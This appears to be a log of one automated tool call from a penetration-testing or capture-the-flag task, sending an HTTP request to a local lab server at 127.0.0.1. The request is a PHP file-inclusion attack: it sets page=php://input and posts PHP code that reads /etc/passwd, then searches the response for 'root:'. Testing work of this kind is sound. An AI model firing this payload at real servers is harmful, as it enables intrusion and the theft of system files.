# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: page_php_input_wrapper_test
- **Call ID**: 3ELkTPRNI2tt9j7xd3xRUaNAKp2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: <?php echo file_get_contents('/etc/passwd'); ?>
content-type: application/x-www-form-urlencoded
https: auto
keyword: 'root:'
method: POST
query-params: page=php://input
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32794/index.php)
[info] request packet (319 bytes):
POST /index.php?page=php%3A%2F%2Finput HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

<?php echo file_get_contents('/etc/passwd'); ?>
[info] remote 127.0.0.1:32794 is open
[info] dns: 167ns, connect: 159.796µs, server: 1.060161ms, total: 1.532866ms
[info] response: HTTP/1.1 200 OK (body size: 9430)
[info] request packet [size:319] saved to /home/djx/yakit-projects/temp/http-request-1811126961.txt
[info] response packet [size:9610] saved to /home/djx/yakit-projects/temp/http-response-3720022124.txt
[info] response packet too large (9610 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
